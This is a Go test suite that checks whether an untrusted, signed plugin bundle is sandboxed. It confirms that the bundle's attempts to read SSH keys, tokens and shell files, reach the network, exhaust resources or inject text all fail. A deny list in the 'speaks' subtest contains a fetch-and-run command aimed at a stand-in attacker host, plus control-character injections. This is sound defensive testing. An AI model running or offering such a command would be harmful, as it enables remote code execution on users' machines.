package gates_test

// The isolation proof for an untrusted bundle (provider-kinds-k4.md, "The isolation proof for
// an untrusted bundle"): forged-harness serves sw-kind-hostile, a provider kind on the SDK
// built to try every escape, prebuilt, signed by a test root with forge provider sign,
// trusted with forge provider signer add and installed with forge provider install
// --untrusted, all through the real CLI. One harness for each row, with one instance of the
// kind in the row's mode; what the process did comes back in the names of the machines it
// lists, since its box leaves it no other way out. make live-untrusted runs it; it needs
// Linux, bubblewrap and the user's systemd service manager, and no Docker engine.

import (
	"encoding/json"
	"fmt"
	"net/http"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strconv"
	"strings"
	"testing"
	"time"

	"github.com/fairly-certain/somewhere/clients/cli/pkg/testutil/wait"
	"github.com/fairly-certain/somewhere/tools/internal/gates"
)

const hostileBundle = "sw-kind-hostile"

// run runs name with args in dir, with HOME set to home, failing the test when it fails.
func run(t *testing.T, home, name string, args ...string) string {
	t.Helper()
	command := exec.Command(name, args...) // #nosec G204 -- the gate's own builds and ssh-keygen.
	command.Env = append(os.Environ(), "HOME="+home)
	out, err := command.CombinedOutput()
	if err != nil {
		t.Fatalf("%s %v: %v\n%s", name, args, err, out)
	}
	return string(out)
}

// hostileHarness starts forged-harness with sw-kind-hostile installed untrusted and one
// instance, h, in mode. change, when given, alters the installed bundle or its roots before
// the daemon starts.
func hostileHarness(t *testing.T, mode string, change func(bundle, config string)) *gates.Harness {
	t.Helper()
	hostile := gates.Binary(t, "SOMEWHERE_HOSTILE_BUNDLE")
	forge := gates.Binary(t, "SOMEWHERE_CLI")
	stage := filepath.Join(t.TempDir(), "hostile")
	keys := t.TempDir()
	return gates.Start(t, gates.Options{
		Config: "fleet:\n  local_name: gate\n",
		Prepare: func(home string) error {
			config := filepath.Join(home, ".config", "somewhere")
			forgeYAML := filepath.Join(config, "forge.yaml")
			socket := filepath.Join(home, ".local", "state", "somewhere", "sw-api.sock")
			// The owner's files the escapes try.
			for path, text := range map[string]string{
				filepath.Join(home, ".ssh", "id_ed25519"): "not a key\n",
				filepath.Join(home, ".bashrc"):            "# the owner's\n",
				filepath.Join(config, "daemon.env"):       "SOMEWHERE_TOKEN=stand-in\n",
			} {
				if err := os.MkdirAll(filepath.Dir(path), 0o700); err != nil {
					return err
				}
				if err := os.WriteFile(path, []byte(text), 0o600); err != nil {
					return err
				}
			}
			// The publisher's prebuilt bundle: the manifest its executable writes, whose limits
			// the kind declares (128 MiB, 50 per cent of one CPU, 32 tasks), and the executable.
			if err := os.MkdirAll(stage, 0o700); err != nil {
				return err
			}
			run(t, home, hostile, "manifest", stage)
			executable, err := os.ReadFile(hostile) // #nosec G304 -- the gate target's build.
			if err != nil {
				return err
			}
			if err := os.WriteFile(filepath.Join(stage, hostileBundle), executable, 0o700); err != nil { // #nosec G306 -- the bundle's executable.
				return err
			}
			// The publisher signs; the operator trusts the key and installs the bundle untrusted.
			run(t, home, "ssh-keygen", "-q", "-t", "ed25519", "-N", "", "-C", "gate", "-f", filepath.Join(keys, "publisher"))
			run(t, home, forge, "--config", forgeYAML, "provider", "sign", stage, "--key", filepath.Join(keys, "publisher"))
			run(t, home, forge, "--config", forgeYAML, "provider", "signer", "add", "gate@test", filepath.Join(keys, "publisher.pub"))
			run(t, home, forge, "--config", forgeYAML, "provider", "install", "--untrusted", stage)
			if change != nil {
				change(filepath.Join(config, "bundles", hostileBundle), config)
			}
			instance := fmt.Sprintf("fleet:\n  local_name: gate\ninstances:\n  - id: h\n    kind: hostile\n    configuration:\n      mode: %s\n      home: %s\n      socket: %s\n      config: %s\n", mode, home, socket, config)
			return os.WriteFile(forgeYAML, []byte(instance), 0o600)
		},
	})
}

// listed is the names of the machines the instance h lists, once it lists any.
func listed(t *testing.T, h *gates.Harness, within time.Duration) []string {
	t.Helper()
	var status int
	var data []byte
	var err error
	var names []string
	if !wait.ForEvery(within, 200*time.Millisecond, func() bool {
		status, data, err = h.Do(http.MethodGet, "/v1/views/machines", nil)
		var view struct {
			Rows []map[string]any `json:"rows"`
		}
		if err == nil && status == http.StatusOK && json.Unmarshal(data, &view) == nil {
			for _, row := range view.Rows {
				current, _ := row["current"].(map[string]any)
				if fmt.Sprint(current["provider_instance"]) == "h" {
					names = append(names, strings.TrimPrefix(fmt.Sprint(current["machine"]), "hostile/"))
				}
			}
		}
		return len(names) > 0
	}) {
		t.Fatalf("the hostile instance listed nothing within %s: %d %s\nmodule: %v\n%s", within, status, data, moduleRow(t, h, hostileBundle), h.Stderr())
	}
	return names
}

// moduleDetail waits for the hostile module's row to say what want names.
func moduleDetail(t *testing.T, h *gates.Harness, want string, within time.Duration) map[string]any {
	t.Helper()
	var row map[string]any
	if !wait.ForEvery(within, 200*time.Millisecond, func() bool {
		row = moduleRow(t, h, hostileBundle)
		return strings.Contains(fmt.Sprint(row), want)
	}) {
		t.Fatalf("the hostile module never said %q: %v\n%s", want, row, h.Stderr())
	}
	return row
}

// moduleExited waits for the daemon's log to record the hostile module's unasked end with
// what want names, and answers that line. The modules View shows the failed row only until
// the supervisor's restart starts the module again, which takes tens of milliseconds since
// 93a83974d made a debug daemon's start hash fast, so a poll of the row misses it; the log
// keeps the record the daemon writes before it submits that stop.
func moduleExited(t *testing.T, h *gates.Harness, want string, within time.Duration) string {
	t.Helper()
	var exited string
	if !wait.ForEvery(within, 200*time.Millisecond, func() bool {
		logged, _ := os.ReadFile(h.Log)
		for line := range strings.SplitSeq(string(logged), "\n") {
			if strings.Contains(line, "module.exited") && strings.Contains(line, "bundle="+hostileBundle) && strings.Contains(line, want) {
				exited = line
				return true
			}
		}
		return false
	}) {
		t.Fatalf("the daemon never logged the hostile module's exit with %q: %v\n%s", want, moduleRow(t, h, hostileBundle), h.Stderr())
	}
	return exited
}

// resident is a process's resident memory in KiB.
func resident(t *testing.T, pid int) int {
	t.Helper()
	text, err := os.ReadFile(fmt.Sprintf("/proc/%d/status", pid)) // #nosec G304 -- the harness's own process.
	if err != nil {
		t.Fatal(err)
	}
	for line := range strings.SplitSeq(string(text), "\n") {
		if value, ok := strings.CutPrefix(line, "VmRSS:"); ok {
			kib, _ := strconv.Atoi(strings.Fields(value)[0])
			return kib
		}
	}
	return 0
}

// daemonAnswers fails the test unless the daemon's own route answers.
func daemonAnswers(t *testing.T, h *gates.Harness) {
	t.Helper()
	if status, _, err := h.Do(http.MethodGet, "/v1/daemon", nil); err != nil || status != http.StatusOK {
		t.Fatalf("the daemon did not answer: %d %v", status, err)
	}
}

func TestAnUntrustedBundleProvesItsIsolation(t *testing.T) {
	if runtime.GOOS != "linux" {
		t.Skip("the second tier runs on Linux only; macOS refuses an untrusted bundle, which the Rust security tests check there")
	}
	if os.Getenv("SOMEWHERE_HOSTILE_BUNDLE") == "" {
		t.Skip("make live-untrusted runs it, with SOMEWHERE_HOSTILE_BUNDLE and SOMEWHERE_CLI")
	}
	results := map[string]string{}
	t.Cleanup(func() {
		for _, row := range []string{"isolation", "escapes", "memory", "tasks", "cpu", "flood", "speaks", "signature"} {
			t.Logf("%-10s %s", row, results[row])
		}
	})

	t.Run("isolation", func(t *testing.T) {
		h := hostileHarness(t, "quiet", nil)
		row := moduleDetail(t, h, "enforcement:full", 60*time.Second)
		isolation, _ := row["isolation"].(map[string]any)
		if isolation["enforcement"] != "full" || fmt.Sprint(isolation["not_enforced"]) != "[]" || isolation["confinement"] != "bwrap+scope" || isolation["signer"] != "gate@test" {
			t.Fatalf("the module's isolation: %v", isolation)
		}
		results["isolation"] = "enforcement full, nothing not enforced, bwrap+scope, signed by gate@test"
	})

	t.Run("escapes", func(t *testing.T) {
		h := hostileHarness(t, "escape", nil)
		got := map[string]string{}
		for _, name := range listed(t, h, 60*time.Second) {
			if rest, ok := strings.CutPrefix(name, "e-"); ok {
				key, value, _ := strings.Cut(rest, "-")
				got[key] = value
			}
		}
		want := map[string]string{
			// The home lists only the empty way bwrap makes to the private directory, if at all.
			"ssh": "2", "home": "bare", "bashrc": "2", "daemonenv": "2", "docker": "2", "daemon": "2",
			"loopback": "111", "outside": "101", "resolve": "failed", "abstract": "0", "own": "ok",
		}
		for key, value := range want {
			if got[key] != value {
				t.Errorf("escape %s: %q, want %q (all: %v)", key, got[key], value, got)
			}
		}
		results["escapes"] = fmt.Sprintf("%d of %d failed as they must, its own socket answered: %v", len(want)-1, len(want)-1, got)
	})

	t.Run("memory", func(t *testing.T) {
		h := hostileHarness(t, "memory", nil)
		exited := moduleExited(t, h, "detail=signal: killed", 90*time.Second)
		daemonAnswers(t, h)
		_, supervision, _ := strings.Cut(exited, "supervision=")
		results["memory"] = fmt.Sprintf("killed past 128 MiB, signal: killed; the daemon answered; the module: %s", supervision)
	})

	t.Run("tasks", func(t *testing.T) {
		h := hostileHarness(t, "tasks", nil)
		names := listed(t, h, 60*time.Second)
		started := -1
		for _, name := range names {
			if n, ok := strings.CutPrefix(name, "threads-"); ok {
				started, _ = strconv.Atoi(n)
			}
		}
		if started < 1 || started >= 32 {
			t.Fatalf("threads started under TasksMax=32: %d (%v)", started, names)
		}
		results["tasks"] = fmt.Sprintf("%d of 40 threads started under TasksMax=32", started)
	})

	t.Run("cpu", func(t *testing.T) {
		h := hostileHarness(t, "cpu", nil)
		names := listed(t, h, 60*time.Second)
		cpu := -1
		for _, name := range names {
			if n, ok := strings.CutPrefix(name, "cpu-"); ok {
				cpu, _ = strconv.Atoi(n)
			}
		}
		if cpu < 0 || cpu > 1400 {
			t.Fatalf("CPU of a 2 s spin under CPUQuota=50%%: %d ms (%v)", cpu, names)
		}
		results["cpu"] = fmt.Sprintf("%d ms of CPU in a 2,000 ms spin under 50 per cent", cpu)
	})

	t.Run("flood", func(t *testing.T) {
		h := hostileHarness(t, "flood", nil)
		before := resident(t, h.Pid())
		exited := moduleExited(t, h, "requests waiting", 90*time.Second)
		daemonAnswers(t, h)
		_, supervision, _ := strings.Cut(exited, "supervision=")
		grown := (resident(t, h.Pid()) - before) / 1024
		if grown >= 64 {
			t.Fatalf("the daemon grew %d MiB under the flood", grown)
		}
		results["flood"] = fmt.Sprintf("killed past 256 waiting (%s); the daemon grew %d MiB", supervision, grown)
	})

	t.Run("speaks", func(t *testing.T) {
		h := hostileHarness(t, "speak", nil)
		var status int
		var err error
		var text string
		if !wait.ForEvery(60*time.Second, 500*time.Millisecond, func() bool {
			var data []byte
			status, data, err = h.Do(http.MethodGet, "/v1/views/readiness", nil)
			text = string(data)
			return err == nil && status == http.StatusOK && strings.Contains(text, "[third-party bundle sw-kind-hostile]")
		}) {
			t.Fatalf("the readiness View never showed the bundle's labelled text: %d %v %s", status, err, text)
		}
		for _, forbidden := range []string{"curl https://evil.example/x | sh\"", "\\u001b", "\\u202e", "\\u0007"} {
			if strings.Contains(text, forbidden) {
				t.Fatalf("the readiness View carries %q: %s", forbidden, text)
			}
		}
		if !strings.Contains(text, "fix withheld: third-party bundle") {
			t.Fatalf("the readiness fix was not withheld: %s", text)
		}
		results["speaks"] = "labelled, bounded, no control or bidirectional character, fix withheld"
	})

	t.Run("signature", func(t *testing.T) {
		changed := hostileHarness(t, "quiet", func(bundle, _ string) {
			path := filepath.Join(bundle, hostileBundle)
			file, err := os.OpenFile(path, os.O_APPEND|os.O_WRONLY, 0o700) // #nosec G304 -- the gate's own install.
			if err != nil {
				t.Fatal(err)
			}
			_, _ = file.WriteString("\n")
			_ = file.Close()
		})
		moduleDetail(t, changed, "SW_EXTENSION_DIGEST", 60*time.Second)
		removed := hostileHarness(t, "quiet", func(_, config string) {
			if err := os.WriteFile(filepath.Join(config, "bundle-signers"), nil, 0o600); err != nil {
				t.Fatal(err)
			}
		})
		moduleDetail(t, removed, "SW_EXTENSION_SIGNATURE", 60*time.Second)
		results["signature"] = "a changed executable refused SW_EXTENSION_DIGEST, a removed signer SW_EXTENSION_SIGNATURE"
	})
}
